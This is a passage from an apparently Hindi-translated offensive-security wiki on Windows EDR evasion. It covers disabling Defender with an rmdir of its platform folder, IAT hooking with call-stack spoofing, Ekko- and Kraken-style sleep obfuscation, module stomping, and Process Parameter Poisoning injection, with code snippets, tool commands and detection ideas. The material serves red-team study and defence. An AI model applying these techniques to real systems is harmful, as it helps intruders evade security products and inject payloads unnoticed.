आपको नई प्रक्रिया का पथ `C:\TMP\AV\` के अंतर्गत दिखना चाहिए और सेवा कॉन्फ़िगरेशन/रजिस्ट्री में भी वही स्थान दिखाई देना चाहिए।

पोस्ट-एक्सप्लॉइटेशन के विकल्प
- DLL साइडलोडिंग/कोड निष्पादन: Defender की एप्लिकेशन डायरेक्टरी से लोड होने वाली DLL डालें/बदलें, ताकि Defender की प्रक्रियाओं में कोड निष्पादित हो सके। ऊपर वाला अनुभाग देखें: [DLL साइडलोडिंग और प्रॉक्सींग](#dll-sideloading--proxying)।
- सेवा को बंद करना/सेवा से वंचित करना: संस्करण-सिमलिंक हटाएँ, ताकि अगली बार शुरू होने पर कॉन्फ़िगर किया गया पथ रिज़ॉल्व न हो और Defender शुरू न हो पाए:
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> ध्यान दें कि यह तकनीक अपने आप विशेषाधिकार-वृद्धि नहीं करती; इसके लिए एडमिन अधिकार आवश्यक हैं।

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>PIC के साथ API/IAT हुकिंग + कॉल-स्टैक स्पूफिंग (Crystal Kit-शैली)

रेड टीम रनटाइम एवेज़न को C2 इम्प्लांट से हटाकर सीधे लक्ष्य मॉड्यूल में ले जा सकती हैं—उसकी Import Address Table (IAT) को हुक करके और चुने हुए API को हमलावर-नियंत्रित, पोज़िशन-इंडिपेंडेंट कोड (PIC) के ज़रिए रूट करके। इससे एवेज़न का दायरा उन कुछ API से आगे बढ़ जाता है जिन्हें कई किट उपलब्ध कराती हैं (जैसे, CreateProcessA), और यही सुरक्षा BOF तथा पोस्ट-एक्सप्लॉइटेशन DLL तक भी पहुँचती है।<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

उच्च-स्तरीय तरीका
- रिफ्लेक्टिव लोडर (प्रीपेंडेड या कंपैनियन) का उपयोग करके लक्ष्य मॉड्यूल के साथ एक PIC ब्लॉब स्टेज करें। PIC स्व-निहित और पोज़िशन-इंडिपेंडेंट होना चाहिए।
- होस्ट DLL लोड होते समय, उसके IMAGE_IMPORT_DESCRIPTOR को देखें और लक्षित इम्पोर्ट (जैसे, CreateProcessA/W, CreateThread, LoadLibraryA/W, VirtualAlloc) की IAT एंट्रियों को पतले PIC रैपर की ओर पॉइंट करने के लिए पैच करें।
- हर PIC रैपर वास्तविक API पते पर टेल-कॉल करने से पहले एवेज़न चलाता है। सामान्य एवेज़न में शामिल हैं:
  - कॉल के आसपास मेमरी को मास्क/अनमास्क करना (जैसे, बीकन क्षेत्रों को एन्क्रिप्ट करना, RWX→RX करना, पेज के नाम/अनुमतियाँ बदलना), फिर कॉल के बाद उन्हें बहाल करना।
  - कॉल-स्टैक स्पूफिंग: एक निरापद स्टैक बनाएँ और लक्ष्य API में ट्रांज़िशन करें, ताकि कॉल-स्टैक विश्लेषण अपेक्षित फ़्रेम तक पहुँचे।<sup>[[9]](#references)</sup>
- अनुकूलता के लिए, ऐसा इंटरफ़ेस एक्सपोर्ट करें जिससे Aggressor स्क्रिप्ट (या समकक्ष) Beacon, BOF और पोस्ट-एक्स DLL के लिए हुक किए जाने वाले API पंजीकृत कर सके।

यहाँ IAT हुकिंग क्यों
- यह किसी भी ऐसे कोड के लिए काम करता है जो हुक किए गए इम्पोर्ट का उपयोग करता है—इसके लिए टूल कोड में बदलाव करने या विशिष्ट API को प्रॉक्सी करने के लिए Beacon पर निर्भर रहने की ज़रूरत नहीं।
- पोस्ट-एक्स DLL को कवर करता है: LoadLibrary* को हुक करने से आप मॉड्यूल लोड (जैसे, System.Management.Automation.dll, clr.dll) इंटरसेप्ट कर सकते हैं और उनके API कॉल पर वही मास्किंग/स्टैक एवेज़न लागू कर सकते हैं।
- CreateProcessA/W को रैप करके, कॉल-स्टैक-आधारित डिटेक्शन के विरुद्ध प्रोसेस-स्पॉनिंग पोस्ट-एक्स कमांड का विश्वसनीय उपयोग फिर से संभव बनाता है।

न्यूनतम IAT हुक स्केच (x64 C/C++ स्यूडोकोड)
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
टिप्पणियाँ
- रिलोकेशन/ASLR के बाद और इम्पोर्ट के पहली बार उपयोग से पहले पैच लागू करें। TitanLdr/AceLdr जैसे रिफ्लेक्टिव लोडर लोड किए गए मॉड्यूल के DllMain के दौरान हुकिंग के उदाहरण हैं।
- रैपर छोटे और PIC-सुरक्षित रखें; पैच करने से पहले कैप्चर किए गए मूल IAT मान के ज़रिए या LdrGetProcedureAddress के ज़रिए वास्तविक API रिज़ॉल्व करें।
- PIC के लिए RW → RX ट्रांज़िशन का उपयोग करें और राइटेबल+एक्ज़ीक्यूटेबल पेज छोड़ने से बचें।

कॉल-स्टैक स्पूफिंग स्टब
- Draugr-शैली के PIC स्टब एक नकली कॉल चेन (निरापद मॉड्यूल में रिटर्न एड्रेस) बनाते हैं और फिर वास्तविक API में पिवट करते हैं।
- यह उन डिटेक्शन को विफल करता है जो संवेदनशील API तक पहुँचने पर Beacon/BOF से आने वाले कैनोनिकल स्टैक की अपेक्षा करते हैं।
- स्टैक कटिंग/स्टैक स्टिचिंग तकनीकों के साथ इस्तेमाल करें, ताकि API प्रोलॉग से पहले अपेक्षित फ़्रेमों के भीतर पहुँचा जा सके।

ऑपरेशनल एकीकरण
- रिफ्लेक्टिव लोडर को post‑ex DLLs के आगे जोड़ें, ताकि DLL लोड होने पर PIC और हुक अपने-आप आरंभ हो जाएँ।
- टार्गेट APIs रजिस्टर करने के लिए Aggressor स्क्रिप्ट का उपयोग करें, ताकि Beacon और BOFs बिना कोड बदले पारदर्शी रूप से उसी evasion path का लाभ उठा सकें।

डिटेक्शन/DFIR संबंधी विचार
- IAT अखंडता: ऐसी एंट्रियाँ जो non‑image (heap/anon) पतों पर resolve होती हैं; import pointers का आवधिक सत्यापन।
- स्टैक विसंगतियाँ: ऐसे return addresses जो लोड की गई images से संबंधित न हों; non‑image PIC पर अचानक संक्रमण; RtlUserThreadStart की असंगत ancestry।
- लोडर टेलीमेट्री: IAT में in‑process writes, import thunks को संशोधित करने वाली शुरुआती DllMain गतिविधि, लोड के समय बनाए गए अप्रत्याशित RX क्षेत्र।
- Image‑load evasion: यदि LoadLibrary* को hook कर रहे हैं, तो मेमरी-मास्किंग घटनाओं से संबंधित automation/clr assemblies के संदिग्ध लोड पर नज़र रखें।

संबंधित बिल्डिंग ब्लॉक्स और उदाहरण
- लोड के दौरान IAT patching करने वाले रिफ्लेक्टिव लोडर (जैसे, TitanLdr, AceLdr)
- मेमरी-मास्किंग हुक (जैसे, simplehook) और stack-cutting PIC (stackcutting)
- PIC कॉल-स्टैक स्पूफिंग स्टब्स (जैसे, Draugr)


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>इम्पोर्ट-टाइम IAT हुकिंग + स्लीप ऑब्फ़स्केशन (Crystal Palace/PICO)

### <span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>रेज़िडेंट PICO के ज़रिए इम्पोर्ट-टाइम IAT हुक

यदि आपका नियंत्रण किसी रिफ्लेक्टिव लोडर पर है, तो आप कस्टम resolver से लोडर के `GetProcAddress` pointer को बदलकर imports को `ProcessImports()` के **दौरान** hook कर सकते हैं; यह resolver पहले hooks जाँचता है:<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- एक **रेज़िडेंट PICO** (स्थायी PIC ऑब्जेक्ट) बनाएँ, जो अस्थायी loader PIC के स्वयं को मुक्त करने के बाद भी बना रहे।
- एक `setup_hooks()` फ़ंक्शन एक्सपोर्ट करें, जो लोडर के import resolver को ओवरराइट करे (जैसे, `funcs.GetProcAddress = _GetProcAddress`)।
- `_GetProcAddress` में ordinal imports को छोड़ें और `__resolve_hook(ror13hash(name))` जैसी hash-आधारित hook lookup का उपयोग करें। यदि कोई hook मौजूद हो, तो उसे लौटाएँ; अन्यथा वास्तविक `GetProcAddress` को कॉल करें।
- Crystal Palace के `addhook "MODULE$Func" "hook"` entries के साथ link time पर hook targets रजिस्टर करें। हुक मान्य बना रहता है, क्योंकि वह रेज़िडेंट PICO के भीतर रहता है।

इससे लोड की गई DLL के code section को लोड के बाद patch किए बिना **इम्पोर्ट-टाइम IAT रीडायरेक्शन** मिलता है।

### <span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>जब टार्गेट PEB-walking का उपयोग करे, तब hook किए जा सकने वाले imports बाध्य करना

इम्पोर्ट-टाइम हुक तभी सक्रिय होते हैं, जब फ़ंक्शन वास्तव में टार्गेट के IAT में मौजूद हो। यदि कोई मॉड्यूल PEB-walk + hash के ज़रिए APIs resolve करता है (कोई import entry नहीं), तो एक वास्तविक import बाध्य करें, ताकि लोडर का `ProcessImports()` पथ उसे देख सके:

- हैश किए गए export resolution (जैसे, `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`) को `&WaitForSingleObject` जैसे सीधे reference से बदलें।
- कंपाइलर एक IAT एंट्री उत्सर्जित करता है, जिससे रिफ्लेक्टिव लोडर द्वारा इंपोर्ट्स का समाधान किए जाने पर इंटरसेप्शन संभव होता है।

### <span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>`Sleep()` में पैच किए बिना Ekko-शैली का स्लीप/आइडल ऑबफ़स्केशन

`Sleep` में पैच करने के बजाय, इम्प्लांट द्वारा उपयोग किए जाने वाले **वास्तविक वेट/IPC प्रिमिटिव्स** को हुक करें (`WaitForSingleObject(Ex)`, `WaitForMultipleObjects`, `ConnectNamedPipe`)। लंबे इंतज़ार के लिए, कॉल को Ekko-शैली की ऑबफ़स्केशन चेन में लपेटें, जो आइडल के दौरान इन-मेमोरी इमेज को एन्क्रिप्ट करती है:<sup>[[31]](#references)[[27]](#references)</sup>

- कॉलबैक्स का एक क्रम शेड्यूल करने के लिए `CreateTimerQueueTimer` का उपयोग करें, जो गढ़े गए `CONTEXT` फ़्रेम के साथ `NtContinue` को कॉल करें।
- आम चेन (x64): इमेज को `PAGE_READWRITE` पर सेट करें → पूरी मैप की गई इमेज पर `advapi32!SystemFunction032` के ज़रिए RC4 एन्क्रिप्ट करें → ब्लॉकिंग वेट करें → RC4 डिक्रिप्ट करें → PE सेक्शन्स पर चलकर **प्रति-सेक्शन अनुमतियाँ बहाल करें** → पूर्णता का संकेत दें।
- `RtlCaptureContext` एक टेम्पलेट `CONTEXT` देता है; इसे कई फ़्रेम में क्लोन करें और हर चरण को लागू करने के लिए रजिस्टर (`Rip/Rcx/Rdx/R8/R9`) सेट करें।

कार्यान्वयन संबंधी बारीकी: लंबे इंतज़ार के लिए “success” लौटाएँ (जैसे, `WAIT_OBJECT_0`), ताकि इमेज मास्क रहने के दौरान कॉलर आगे बढ़ता रहे। यह पैटर्न आइडल अवधि में मॉड्यूल को स्कैनर से छिपाता है और “patched `Sleep()`” वाले पारंपरिक सिग्नेचर से बचता है।

डिटेक्शन के विचार (टेलीमेट्री-आधारित)
- `CreateTimerQueueTimer` कॉलबैक्स के ऐसे झुंड, जो `NtContinue` की ओर संकेत करते हों।
- बड़े, लगातार और इमेज-आकार के बफ़र्स पर `advapi32!SystemFunction032` का उपयोग।
- बड़ी रेंज पर `VirtualProtect` के बाद प्रति-सेक्शन अनुमतियों को कस्टम तरीके से बहाल करना।

### <span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>स्लीप-ऑबफ़स्केशन गैजेट्स के लिए रनटाइम CFG पंजीकरण

CFG-सक्षम लक्ष्यों पर, `jmp [rbx]` या `jmp rdi` जैसे मिड-फ़ंक्शन गैजेट में पहली अप्रत्यक्ष जंप आम तौर पर `STATUS_STACK_BUFFER_OVERRUN` के साथ प्रक्रिया को क्रैश कर देगी, क्योंकि गैजेट मॉड्यूल के CFG मेटाडेटा में मौजूद नहीं होता। मज़बूत सुरक्षा वाली प्रक्रियाओं में Ekko/Kraken-शैली की चेन को चालू रखने के लिए:<sup>[[30]](#references)</sup>

- चेन द्वारा उपयोग किए जाने वाले हर अप्रत्यक्ष गंतव्य को `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` और `CFG_CALL_TARGET_VALID` एंट्रीज़ के साथ पंजीकृत करें।
- लोड की गई इमेजों (`ntdll`, `kernel32`, `advapi32`) के अंदर के पतों के लिए, `MEMORY_RANGE_ENTRY` को **इमेज बेस** से शुरू होकर **पूरे इमेज आकार** तक विस्तृत होना चाहिए।
- मैन्युअल रूप से मैप किए गए/PIC/स्टॉम्प किए गए क्षेत्रों के लिए, इसके बजाय **एलोकेशन बेस** और एलोकेशन आकार का उपयोग करें।
- सिर्फ़ डिस्पैच गैजेट को ही नहीं, बल्कि अप्रत्यक्ष रूप से पहुँचने वाले एक्सपोर्ट्स (`NtContinue`, `SystemFunction032`, `VirtualProtect`, `GetThreadContext`, `SetThreadContext`, वेट/इवेंट सिस्टम कॉल) और हमलावर-नियंत्रित उन सभी एक्ज़ीक्यूटेबल सेक्शन्स को भी चिह्नित करें, जो अप्रत्यक्ष लक्ष्य बनेंगे।

इससे ROP/JOP-शैली की स्लीप चेन “केवल गैर-CFG प्रक्रियाओं में काम करती है” से बदलकर `explorer.exe`, ब्राउज़रों, `svchost.exe` और `/guard:cf` के साथ कंपाइल किए गए अन्य एंडपॉइंट्स के लिए पुनः उपयोग योग्य प्रिमिटिव बन जाती हैं।

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>सोती हुई थ्रेड्स के लिए CET-सुरक्षित स्टैक स्पूफिंग

पूरा `CONTEXT` बदलना शोर पैदा करता है और CET Shadow Stack सिस्टम पर विफल हो सकता है, क्योंकि स्पूफ़ किया गया `Rip` फिर भी हार्डवेयर शैडो स्टैक से मेल खाना चाहिए। स्लीप-मास्किंग का अधिक सुरक्षित पैटर्न यह है:<sup>[[30]](#references)</sup>

- उसी प्रक्रिया में कोई दूसरी थ्रेड चुनें और `NtQueryInformationThread` के ज़रिए उसके `NT_TIB` / TEB स्टैक बाउंड्स (`StackBase`, `StackLimit`) पढ़ें।
- मौजूदा थ्रेड के वास्तविक TEB/TIB का बैकअप लें।
- `GetThreadContext` के साथ वास्तविक स्लीपिंग संदर्भ कैप्चर करें।
- स्पूफ संदर्भ में **केवल** वास्तविक `Rip` कॉपी करें और स्पूफ किए गए `Rsp`/स्टैक स्थिति को जस का तस रखें।
- स्लीप विंडो के दौरान, स्पूफ थ्रेड का `NT_TIB` मौजूदा TEB में कॉपी करें, ताकि स्टैक वॉकर किसी वैध स्टैक रेंज के भीतर अनवाइंड करें।
- प्रतीक्षा पूरी होने के बाद, मूल TIB और थ्रेड संदर्भ पुनर्स्थापित करें।

इससे CET-संगत इंस्ट्रक्शन पॉइंटर बना रहता है, जबकि उन EDR स्टैक वॉकरों को गुमराह किया जाता है जो अनवाइंड को सत्यापित करने के लिए TEB स्टैक मेटाडेटा पर भरोसा करते हैं।

### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>APC-आधारित विकल्प: Kraken Mask

यदि टाइमर-क्यू डिस्पैच पर बहुत आसानी से हस्ताक्षर की पहचान हो जाती है, तो वही स्लीप-एन्क्रिप्ट-स्पूफ-पुनर्स्थापना क्रम कतारबद्ध APC का उपयोग करके निलंबित सहायक थ्रेड से चलाया जा सकता है:<sup>[[27]](#references)</sup>

- `NtTestAlert` को एंट्रीपॉइंट बनाकर एक सहायक थ्रेड बनाएँ।
- `NtQueueApcThread` से तैयार `CONTEXT` फ़्रेम/APC कतारबद्ध करें और उन्हें `NtAlertResumeThread` से पूरा करें।
- डिफ़ॉल्ट 64 KB थ्रेड स्टैक को समाप्त होने से बचाने के लिए, चेन की स्थिति सहायक स्टैक के बजाय हीप पर रखें।
- शुरुआत के इवेंट को परमाणु रूप से सिग्नल करने और ब्लॉक होने के लिए `NtSignalAndWaitForSingleObject` का उपयोग करें।
- TIB/संदर्भ पुनर्स्थापित करने से पहले मुख्य थ्रेड को निलंबित करें (`NtSuspendThread` → पुनर्स्थापित करें → `NtResumeThread`), ताकि उस रेस विंडो को कम किया जा सके जिसमें स्कैनर आधा-पुनर्स्थापित स्टैक पकड़ सकता है।

यह वही RC4 मास्किंग और स्टैक-स्पूफिंग लक्ष्य बनाए रखते हुए `CreateTimerQueueTimer` + `NtContinue` हस्ताक्षर को सहायक-थ्रेड/APC हस्ताक्षर से बदल देता है।

पता लगाने के अतिरिक्त विचार
- स्लीप, प्रतीक्षा या APC डिस्पैच से ठीक पहले `NtSetInformationVirtualMemory` को `VmCfgCallTargetInformation` के साथ उपयोग करना।
- `GetThreadContext`/`SetThreadContext` को `WaitForSingleObject(Ex)`, `NtWaitForSingleObject`, `NtSignalAndWaitForSingleObject` या `ConnectNamedPipe` के आसपास लपेटना।
- `NtQueryInformationThread` के बाद मौजूदा थ्रेड की TEB/TIB स्टैक सीमाओं में सीधे राइट करना।
- ऐसी `NtQueueApcThread`/`NtAlertResumeThread` चेन, जो अप्रत्यक्ष रूप से `SystemFunction032`, `VirtualProtect` या सेक्शन-अनुमति पुनर्स्थापना सहायक तक पहुँचती हैं।
- सिग्नेचर किए गए मॉड्यूल के भीतर डिस्पैच पिवट के रूप में `FF 23` (`jmp [rbx]`) या `FF E7` (`jmp rdi`) जैसे छोटे गैजेट हस्ताक्षरों का बार-बार उपयोग।


## <span class="translation-source-anchor" id="precision-module-stomping"></span>प्रिसीजन मॉड्यूल स्टॉम्पिंग

मॉड्यूल स्टॉम्पिंग, स्पष्ट निजी एक्ज़िक्यूटेबल मेमोरी आवंटित करने या कोई नई बलि DLL लोड करने के बजाय, **लक्ष्य प्रक्रिया के भीतर पहले से मैप किए गए DLL के `.text` सेक्शन से पेलोड चलाती है**। ओवरराइट लक्ष्य एक **लोड की गई, डिस्क-समर्थित इमेज** होनी चाहिए, जिसका कोड स्पेस उन कोड पाथ को दूषित किए बिना पेलोड समा सके जिनकी प्रक्रिया को अब भी आवश्यकता है।<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>विश्वसनीय लक्ष्य चयन

`uxtheme.dll` या `comctl32.dll` जैसे आम मॉड्यूल पर भोलेपन से स्टॉम्पिंग करना अविश्वसनीय है: DLL संभव है कि रिमोट प्रक्रिया में लोड न हो, और बहुत छोटा कोड क्षेत्र प्रक्रिया को क्रैश कर देगा। अधिक विश्वसनीय कार्यप्रवाह यह है:

1. लक्ष्य प्रक्रिया के मॉड्यूल की सूची बनाएँ और पहले से लोड किए गए DLL की **केवल नामों वाली शामिल-सूची** रखें।
2. पहले पेलोड बनाएँ और उसका **सटीक बाइट आकार** दर्ज करें।
3. डिस्क पर संभावित DLL स्कैन करें और PE सेक्शन **`.text` `Misc_VirtualSize`** की तुलना पेलोड के आकार से करें। यह फ़ाइल के आकार से अधिक महत्वपूर्ण है, क्योंकि यह निष्पादन योग्य सेक्शन का आकार दर्शाता है **जब उसे मेमोरी में मैप किया जाता है**।
4. **एक्सपोर्ट एड्रेस टेबल (EAT)** को पार्स करें और स्टॉम्प की शुरुआत का ऑफ़सेट चुनने के लिए किसी एक्सपोर्ट किए गए फ़ंक्शन का RVA चुनें।
5. **प्रभाव-क्षेत्र** की गणना करें: यदि पेलोड चुने गए फ़ंक्शन की सीमा से बड़ा है, तो वह मेमोरी में उसके बाद व्यवस्थित आस-पास के एक्सपोर्ट को ओवरराइट कर देगा।

आम तौर पर उपयोग में देखे जाने वाले रिकॉन/चयन हेल्पर:

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

ऑपरेशनल नोट्स
- रिमोट प्रक्रिया में **पहले से लोड** DLL को प्राथमिकता दें, ताकि `LoadLibrary`/अनपेक्षित इमेज लोड से जुड़ी टेलीमेट्री से बचा जा सके।
- ऐसे एक्सपोर्ट चुनें जिन्हें लक्ष्य एप्लिकेशन शायद ही कभी चलाता हो; अन्यथा, थ्रेड बनने से पहले या बाद में सामान्य कोड पथ स्टॉम्प किए गए बाइट तक पहुँच सकते हैं।
- बड़े इम्प्लांट में अक्सर शेलकोड एम्बेड करने का तरीका स्ट्रिंग लिटरल से बदलकर **बाइट-अरे/ब्रेस्ड इनिशियलाइज़र** करना पड़ता है, ताकि इंजेक्टर स्रोत में पूरा बफ़र सही तरह से दर्शाया जा सके।

पता लगाने के तरीके
- अधिक प्रचलित निजी RWX/RX आवंटनों के बजाय **इमेज-समर्थित निष्पादन योग्य पेजों** (`MEM_IMAGE`, `PAGE_EXECUTE*`) में रिमोट राइट।
- ऐसे एक्सपोर्ट एंट्री पॉइंट जिनके मेमोरी में मौजूद बाइट अब डिस्क पर मौजूद बैकिंग फ़ाइल से मेल नहीं खाते।
- ऐसे रिमोट थ्रेड या कॉन्टेक्स्ट पिवट, जिनका निष्पादन किसी वैध DLL एक्सपोर्ट के भीतर शुरू होता है और जिसके शुरुआती बाइट हाल ही में बदले गए हों।
- DLL `.text` पेजों पर संदिग्ध `VirtualProtect(Ex)` / `WriteProcessMemory` क्रम, जिसके बाद थ्रेड बनाया जाता है।

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>प्रोसेस पैरामीटर पॉइज़निंग (P3)

प्रोसेस पैरामीटर पॉइज़निंग (P3), **प्रोसेस-इंजेक्शन / EDR-चकमा** देने की एक तकनीक है, जो पारंपरिक रिमोट राइट पथ (`VirtualAllocEx` + `WriteProcessMemory`) से बचती है। पहले से चल रहे लक्ष्य में बाइट कॉपी करने के बजाय, यह इस तथ्य का दुरुपयोग करती है कि Windows **चयनित `CreateProcessW` स्टार्टअप पैरामीटर को चाइल्ड प्रोसेस में कॉपी करता है** और उन्हें `PEB->ProcessParameters` के भीतर संग्रहीत करता है। (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>`CreateProcessW` द्वारा कॉपी किए जाने वाले पॉइज़न किए जा सकने वाले कैरियर

उपयोगी कैरियर हैं:

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment` (`CREATE_UNICODE_ENVIRONMENT` के साथ) → `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

कैरियर के लिए व्यावहारिक सीमाएँ:

- `lpCommandLine` को `CreateProcessW` के लिए **लिखने योग्य मेमोरी** की ओर संकेत करना चाहिए, और इसकी सीमा null terminator सहित **32,767 Unicode वर्ण** है।
- `lpEnvironment` एक Unicode एनवायरनमेंट ब्लॉक होना चाहिए, जिसमें लगातार `NAME=VALUE\0` स्ट्रिंग हों और अंत में एक अतिरिक्त `\0` हो।
- `lpReserved` आधिकारिक रूप से आरक्षित है, इसलिए `ShellInfo` मैपिंग को स्थिर, दस्तावेज़ीकृत अनुबंध के बजाय कार्यान्वयन का विवरण माना जाना चाहिए।

इससे सामान्य प्रक्रिया निर्माण **पेलोड-स्थानांतरण प्रिमिटिव** बन जाता है। ऑपरेटर हमलावर-नियंत्रित स्टार्टअप डेटा के साथ चाइल्ड प्रक्रिया बनाता है और Windows को क्रॉस-प्रोसेस कॉपी करने देता है।

### <span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>रिमोट राइट API के बिना रिमोट लुकअप प्रवाह

चाइल्ड बनने के बाद, कॉपी किए गए बफ़र का पता लगाने के लिए **केवल-पढ़ने वाले** प्रिमिटिव का उपयोग करें:

1. `NtQueryInformationProcess(ProcessBasicInformation)` → `PROCESS_BASIC_INFORMATION.PebBaseAddress` प्राप्त करें
2. रिमोट `PEB` पढ़ें
3. `PEB.ProcessParameters` तक जाएँ
4. `RTL_USER_PROCESS_PARAMETERS` पढ़ें
5. चुने हुए पॉइंटर का उपयोग करें:
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

न्यूनतम प्रवाह:

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>कॉपी किए गए पैरामीटर बफ़र को निष्पादित करना

कॉपी किया गया पैरामीटर क्षेत्र आमतौर पर `RW` होता है, निष्पादन योग्य नहीं। एक सामान्य P3 चेन यह है:

1. प्रक्रिया सामान्य रूप से बनाएँ (निलंबित अवस्था में नहीं)
2. `NtProtectVirtualMemory` / `VirtualProtectEx` से चुने गए पैरामीटर पेज को निष्पादन योग्य बनाएँ
3. `PROCESS_INFORMATION` में पहले से लौटाए गए मुख्य थ्रेड हैंडल का पुनः उपयोग करें
4. `NtSetContextThread` से निष्पादन को रीडायरेक्ट करें (`CONTEXT_CONTROL`, `RIP` को ओवरराइट करें)

क्लासिक थ्रेड हाईजैकिंग वर्कफ़्लो के विपरीत, इसके लिए **आवश्यक नहीं है** कि `SuspendThread` / `ResumeThread` का उपयोग किया जाए; लौटाए गए मुख्य थ्रेड हैंडल पर सीधे कॉन्टेक्स्ट बदला जा सकता है।

इससे इंजेक्शन के लिए आमतौर पर मॉनिटर किए जाने वाले कई API से बचा जा सकता है:

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- अक्सर `SuspendThread` / `ResumeThread` से भी

### <span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>नल-बाइट की सीमा और चरणबद्ध शेलकोड

तीनों कैरियर **स्ट्रिंग या स्ट्रिंग-जैसे डेटा** हैं, इसलिए `0x00` वाला कच्चा पेलोड स्थानांतरण के दौरान कट जाता है। एक व्यावहारिक उपाय **नल-मुक्त पहला चरण** है, जो रनटाइम पर कॉन्स्टेंट दोबारा बनाता है और फिर कोई भी दूसरा चरण लोड करता है।

एक सरल पैटर्न XOR-आधारित कॉन्स्टेंट संश्लेषण है:

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

इससे पहला चरण ट्रांसपोर्ट किए गए पैरामीटर में नल बाइट एम्बेड किए बिना स्टैक स्ट्रिंग, API आर्ग्युमेंट, DLL पाथ या दूसरे चरण का शेलकोड लोडर बना सकता है।

### <span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>पहले चरण से स्टैक-आधारित API कॉल

जब पहले चरण को `LoadLibraryA` जैसे API कॉल करने हों, तो वह:

- टार्गेट स्टैक पर स्ट्रिंग/बफ़र पुश कर सकता है
- **32-बाइट x64 शैडो स्पेस** आरक्षित कर सकता है
- `RCX`, `RDX`, `R8`, `R9` को कॉन्स्टेंट या `RSP`-सापेक्ष पॉइंटर पर सेट कर सकता है
- कॉल से पहले `RSP` को **16-बाइट संरेखित** रख सकता है

इसके बाद दूसरा चरण स्टैक से `PAGE_READWRITE` आवंटन में कॉपी किया जा सकता है, `VirtualProtect` से उसे `PAGE_EXECUTE_READ` में बदला जा सकता है और फिर उस पर जंप किया जा सकता है—इस तरह सीधे RWX आवंटन से बचा जा सकता है।

### <span class="translation-source-anchor" id="detection-ideas"></span>पता लगाने के तरीके

लेखकों द्वारा बताए गए अच्छे जाँच अवसर:

- `VirtualProtectEx` / `NtProtectVirtualMemory` द्वारा **प्रोसेस-पैरामीटर पेजों को एक्ज़ीक्यूटेबल बनाना**
- उस सुरक्षा बदलाव के बाद `SetThreadContext` / `NtSetContextThread` का इस्तेमाल
- `PEB` को रिमोट तरीके से पढ़ना और फिर `RTL_USER_PROCESS_PARAMETERS` को पढ़ना
- प्रोसेस निर्माण के दौरान असामान्य रूप से लंबे / उच्च-एंट्रॉपी वाले `lpCommandLine`, `lpEnvironment`, या `STARTUPINFO.lpReserved` मान

### <span class="translation-source-anchor" id="notes"></span>टिप्पणियाँ

- P3 एक **क्रॉस-प्रोसेस ट्रांसफ़र तरकीब** है, अपने आप में पूर्ण एक्ज़ीक्यूशन प्रिमिटिव नहीं: कॉपी किए गए पैरामीटर के लिए अब भी एक्ज़ीक्यूट अनुमति में बदलाव और एक्ज़ीक्यूशन को रीडायरेक्ट करने का तरीका ज़रूरी है।
- लेखकों ने `RtlCreateProcessReflection` / Dirty Vanity पर विचार किया, लेकिन इसे अस्वीकार कर दिया, क्योंकि यह आंतरिक रूप से `NtWriteVirtualMemory` और `NtCreateThreadEx` जैसे संदिग्ध प्रिमिटिव तक पहुँचता है।

थ्रेड विवरणों के ज़रिए किसी **मौजूदा** Windows प्रोसेस में पेलोड पहुँचाने और फिर प्रतीक्षारत थ्रेड के रिटर्न एड्रेस को हाईजैक करने के लिए, [थ्रेड नेम-कॉलिंग और प्रतीक्षारत थ्रेड हाईजैकिंग](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md) देखें।

